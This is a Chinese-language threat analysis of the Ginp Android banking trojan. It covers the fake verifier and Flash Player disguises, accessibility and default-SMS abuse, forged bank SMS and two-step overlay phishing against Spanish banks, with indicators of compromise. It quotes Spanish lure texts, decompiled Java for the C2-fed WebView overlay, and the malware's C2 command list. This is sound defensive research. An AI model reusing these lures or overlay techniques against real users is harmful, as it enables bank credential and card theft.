# [事件] Ginp安卓银行木马伪装验证与播放工具诱导无障碍自授默认短信角色并伪造收件箱银行通知案

* **攻击类型**：Android 银行木马 · 伪装应用侧载诱导、无障碍服务（Accessibility Service）自授默认短信应用权限、虚假推送与本地伪造入站银行短信诱饵、双步 WebView 覆盖层（Overlay Attack）窃密及截屏回传
* **活跃时间与地区**：2019 年 6 月初现（早期为简易短信窃取器），2019 年 8 月扩展为银行木马，2019 年 10 月末由 Kaspersky 首次公开披露，2019 年 11 月 ThreatFabric 分析发现其第 3 至第 5 个迭代版本（5 个月内至少发布 5 个版本），2020 年 2 月初及 2 月底先后新增本地伪造入站短信功能与屏幕截图回传能力 · 主要瞄准**西班牙**（共针对 7 家西班牙银行旗下 24 个应用，早期亦曾波及**波兰**和**英国**）
* **涉事软件与样本**：
  * **恶意家族**：Ginp（部分组件命名、权限申请逻辑与 `SharedPreferences` 键名复用自 2019 年初泄露的 Anubis 银行木马源码）
  * **伪装应用名称、包名与 SHA-256 哈希**（ThreatFabric 披露样本）：
    * `Google Play Verificator`（包名：`sing.guide.false`，SHA-256：`0ee075219a2dfde018f17561467272633821d19420c08cba14322cc3b93bb5d5`）
    * `Google Play Verificator`（包名：`park.rather.dance`，SHA-256：`087a3beea46f3d45649b7506073ef51c784036629ca78601a4593759b253d1b7`）
    * `Adobe Flash Player`（包名：`ethics.unknown.during`，SHA-256：`5ac6901b232c629bc246227b783867a0122f62f9e087ceb86d83d991e92dba2f`）
    * `Adobe Flash Player`（包名：`solution.rail.forward`，SHA-256：`7eb239cc86e80e6e1866e2b3a132b5af94a13d0d24f92068a6d2e66cfe5c2cea`）
    * `Adobe Flash Player`（包名：`com.pubhny.hekzhgjty`，SHA-256：`14a1b1dce69b742f7e258805594f07e0c5148b6963c12a8429d6e15ace3a503c`）
    * `Adobe Flash Player`（包名：`sentence.fancy.humble`，SHA-256：`78557094dbabecdc17fb0edb4e3a94bae184e97b1b92801e4f8eb0f0626d6212`）
  * **核心覆盖目标（24 个唯一应用包名）**：
    * 通用信用卡窃取层目标：`com.android.vending`（Google Play Store）；早期版本亦覆盖 Facebook、WhatsApp、Skype、Twitter、Chrome、Instagram、Snapchat、Viber
    * 西班牙银行目标（23 个）：CaixaBank 系列（`es.lacaixa.hceicon2`、`es.lacaixa.mobile.android.newwapicon`、`es.caixabank.caixabanksign`、`es.caixabank.mobile.android.tablet`、`com.imaginbank.app`、`es.lacaixa.app.multiestrella`）、Bankinter 系列（`com.bankinter.launcher`、`com.bankinter.bkwallet`、`com.bankinter.coincwallet`、`com.bankinter.bankintercard`）、Bankia 系列（`es.cm.android`、`com.bankia.wallet`、`es.cm.android.tablet`）、BBVA 系列（`com.bbva.bbvacontigo`、`com.bbva.netcash`）、EVO Banco 系列（`es.evobanco.bancamovil`、`com.redsys.bizum`）、Kutxabank 系列（`com.kutxabank.android`、`es.redsys.walletmb.app.kutxa.pro`）、Santander 系列（`es.bancosantander.apps`、`es.banconsantander.app.tablet`、`es.bancosantander.android.confirming`、`com.tm.sanstp`）
  * **高危权限与能力**：无障碍服务（Accessibility Service）、默认短信应用角色（Default SMS App）、设备管理器（Device Admin）、忽略电池优化、短信收发与读取、通话呼叫转移、联系人与已装应用列表采集、屏幕截图流回传

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：伪装验证器与播放组件诱导侧载

* **行为序列与强迫交互**：
  1. 2019 年 6 月初的早期变种将 APK 伪装为「Google Play Verificator」（谷歌应用商店验证工具），以基础短信窃取器形态传播，收集并回传收发短信至 C2。
  2. 2019 年 8 月及后续迭代版本改用「Adobe Flash Player」等常见播放或系统组件名义诱导受害者开启「未知来源」并侧载安装恶意 APK。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体弹窗文字，仅确认安装包以 `"Google Play Verificator"` 与 `"Adobe Flash Player"` 名义伪装诱骗安装。

#### 阶段 2：首次启动隐藏图标并诱导开启无障碍服务与自动赋权

* **行为序列与强迫交互**：
  1. 受害者首次启动恶意应用后，Ginp 立即从桌面应用抽屉中隐藏自身图标以逃避感知。
  2. 紧接着，木马弹出无障碍服务授权引导界面，诱使受害者手动开启无障碍服务（Accessibility Service）权限。
  3. 一旦无障碍服务获批，木马无需受害者进一步确认，即通过模拟点击自动为自身授予电池优化白名单豁免、动态短信收发与通话权限，并可根据 C2 指令（`ENABLE_HIDDEN_SMS`）自动将自身设为系统默认短信应用或申请设备管理器权限（`START_ADMIN`）。
* **真实诱骗原话 / 界面文案**：原文未逐字摘录无障碍引导屏内的西语/英语文本（ThreatFabric 报告以截图展示其请求开启无障碍服务流程）。

#### 阶段 3：伪造推送通知与凭空写入本地银行入站短信诱发查账

* **行为序列与强迫交互**：
  1. 为解决受害者长期不主动打开目标银行 App、覆盖层难以触发的问题，2020 年 2 月初 Ginp 引入了虚假推送通知、弹窗提示及「本地伪造入站短信（Fake Incoming SMS）」能力。
  2. 木马向受害者发送伪装成 Google Pay 或西班牙银行（如 BBVA）的推送通知与弹窗，诱导其点击进入 Play 商店或手机银行核对卡信息或异常交易；其中部分假通知甚至附带银行真实客服电话，企图在受害者致电前抢先促使其打开手机银行 App 查看「可疑交易」。
  3. 针对容易被直接划掉的推送通知，Ginp 进一步利用已获取的默认短信应用能力，在受害者收件箱内凭空生成并插入看似来自银行或 Google 的入站短信（无基站真实来信），提示存在大额待确认付款，迫使受害者打开手机银行客户端核查。

> **【虚假 Google Pay 补卡推送通知】**
> * `"Google Pay: Nos faltan los detalles de su tarjeta de crédito o débito. Utilice Play Store para agregarlos de manera segura."`（Google Pay：我们缺少您的信用卡或借记卡详细信息。请使用 Play Store 应用安全添加。）
>
> **【虚假银行账户异常推送通知】**
> * `"B**A: Actividad sospechosa en su cuenta de B**A. Por favor, revise las ultimas transacciones y llame al 91 *** ** 26."`（B\*\*A：在您的 B\*\*A 账户上检测到可疑活动。请核查近期交易并致电 91 \*\*\* \*\* 26。）
>
> **【本地伪造银行收件箱入站短信（Kaspersky 实测截图原文）】**
> * `"[银行名称]: Tiene un pago pendiente de 3913.25 EUR. Por favor, confirme o rechace en la banca movil!"`（[银行名称]：您有一笔 3913.25 欧元的待处理付款。请在手机银行中确认或拒绝！）

![阶段 3 实景（报告原图）：Ginp 本地伪造的银行入站短信在系统收件箱列表与详情页中的展示效果](../../../../assets/report_screenshots/p1_perm/www-kaspersky-com-84cadc322d_f4b4056c.png)

#### 阶段 4：双步 WebView 覆盖层窃密、短信劫持与防撤权持久化

* **行为序列与强迫交互**：
  1. 受害者打开 Google Play Store 或受诱骗打开 23 个西班牙银行 App 之一时，Ginp 通过无障碍服务监测前台包名，立即弹出全屏 `WebView` 加载由 C2 按包名、设备 ID、国家与语言动态下发的钓鱼 HTML 页面。
  2. 针对 Google Play Store，木马弹出高度逼真的银行卡绑定页面直接窃取信用卡/借记卡资料；针对全部银行目标，木马采用**两步式覆盖层**：第一步伪造原版网银登录页窃取账号密码，第二步弹出卡片信息表单以「验证用户身份」为名要求填写银行卡号、有效期与 CVV 等明细。
  3. 受害者提交第二步表单后，钓鱼页面跳转包含 `|DONE|` 标记的 URL，木马随即将该应用包名加入本地忽略名单（`addPackageToIgnore`）并关闭覆盖层，使用户以为核验通过，降低怀疑。
  4. 后端收割阶段，木马同步上传通讯录、全部本地短信及实时截屏流（2020 年 2 月底从 Anubis 引入），配合拦截银行一次性验证码短信与呼叫转移（`CALL_FORWARD`）完成资金盗刷；同时可通过 `ENABLE_ACCESSIBILITY` 指令阻止用户在系统设置中关闭无障碍服务，实现防撤权与防卸载持久化。
* **真实诱骗原话 / 界面文案**：原文未单独摘录各银行双步覆盖层 HTML 表单内的具体西班牙语字段文字，但确认第一步索取网银登录凭据，第二步以「验证用户身份（validate the user identity）」要求补录信用卡信息。

---

### 真实样本静态逆向与代码对抗特征

* **动态 WebView 钓鱼覆盖层加载逻辑（ThreatFabric 逆向还原）**：
  Ginp 在触发覆盖层 `ActivityInjection` 时，读取配置键 `INJ_URL` 并拼接目标应用包名、设备 `ANDROID_ID` 与系统国家/语言代码向 C2 请求定制钓鱼页：

```java
protected void onCreate(Bundle arg6) {
    super.onCreate(arg6);
    this.packageName = this.getIntent().getStringExtra("packageName");
    this.mContext = this;
    String v6 = this.store.get(this, "INJ_URL");
    Utils v0 = this.Tools;
    v0.Log(this, "[Injector] Starting injection on " + this.packageName, Boolean.valueOf(true));
    WebView v0_1 = new WebView(this);
    v0_1.getSettings().setJavaScriptEnabled(true);
    v0_1.setScrollBarStyle(0);
    v0_1.setWebViewClient(new MyWebViewClient(this, null));
    v0_1.setWebChromeClient(new MyWebChromeClient(this, null));
    String v1_1 = Resources.getSystem().getConfiguration().locale.getCountry();
    String v2 = Resources.getSystem().getConfiguration().locale.getLanguage();
    v0_1.loadUrl(v6 + "?package=" + this.packageName + "&device_id=" + this.store.get(this, "ANDROID_ID") + "&country=" + v1_1.toLowerCase() + "&lang=" + v2.toLowerCase());
    this.setContentView(v0_1);
}
```

* **双步收割完成标记与静默退出机制**：
  在 `MyWebViewClient.onPageFinished` 中检测回调 URL 是否包含 `|DONE|` 字符串；一旦命中即记录日志并将目标包名写入忽略列表以停止重复弹窗：

```java
public void onPageFinished(WebView arg3, String arg4) {
    if(arg4.contains("|DONE|")) {
        Utils v3 = ActivityInjection.this.Tools;
        Context v4 = ActivityInjection.this.mContext;
        v3.Log(v4, "[Injector] Grabbing on " + ActivityInjection.this.packageName + " completed.", Boolean.valueOf(true));
        ActivityInjection.this.Tools.addPackageToIgnore(ActivityInjection.this.mContext, ActivityInjection.this.packageName);
        ActivityInjection.this.finish();
    }
}
```

* **Anubis 源码复用与配置持久化特征**：
  * 从第 3 版起放弃早期的类变量硬编码存储，改用与 Anubis 完全一致的 `SharedPreferences` 配置键名：`isAccessibility`、`time_work`、`time_start_permission`、`url_inj`，部分 Android 组件名及轮询赋权代码亦直接复用自 Anubis。
  * 具备模拟器检测（Emulation-detection）、应用图标隐藏、辅助 C2 列表与防关闭无障碍等自我保护机制。
* **C2 核心控制指令集**：
  `START_PERMISSIONS`（触发无障碍、电池优化豁免与动态权限申请）、`ENABLE_HIDDEN_SMS` / `DISABLE_HIDDEN_SMS`（设为/取消默认短信应用）、`ENABLE_ACCESSIBILITY` / `DISABLE_ACCESSIBILITY`（锁定/解锁防止用户关闭无障碍）、`ENABLE_EXTENDED_INJECT` / `DISABLE_EXTENDED_INJECT`（开关银行覆盖层）、`ENABLE_CC_GRABBER` / `DISABLE_CC_GRABBER`（开关 Play Store 卡信息窃取层）、`WRITE_INJECTS` / `READ_INJECTS` / `INJECT_PACKAGE` / `CLEAN_IGNORE_PKG`（维护覆盖层目标列表）、`START_ADMIN`（请求设备管理器）、`ALL_SMS` / `SEND_SMS` / `SEND_BULK_SMS` / `CALL_FORWARD`（短信收发与呼叫转移）、`GET_APPS` / `GET_CONTACTS` / `NEW_URL` / `PING_DELAY` / `KILL`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Ginp mobile Trojan fakes incoming SMS messages - Kaspersky](https://www.kaspersky.com/blog/ginp-mobile-banking-trojan/32478)
  * [Ginp - A malware patchwork borrowing from Anubis - Threat Fabric](https://www.threatfabric.com/blogs/ginp_a_malware_patchwork_borrowing_from_anubis)
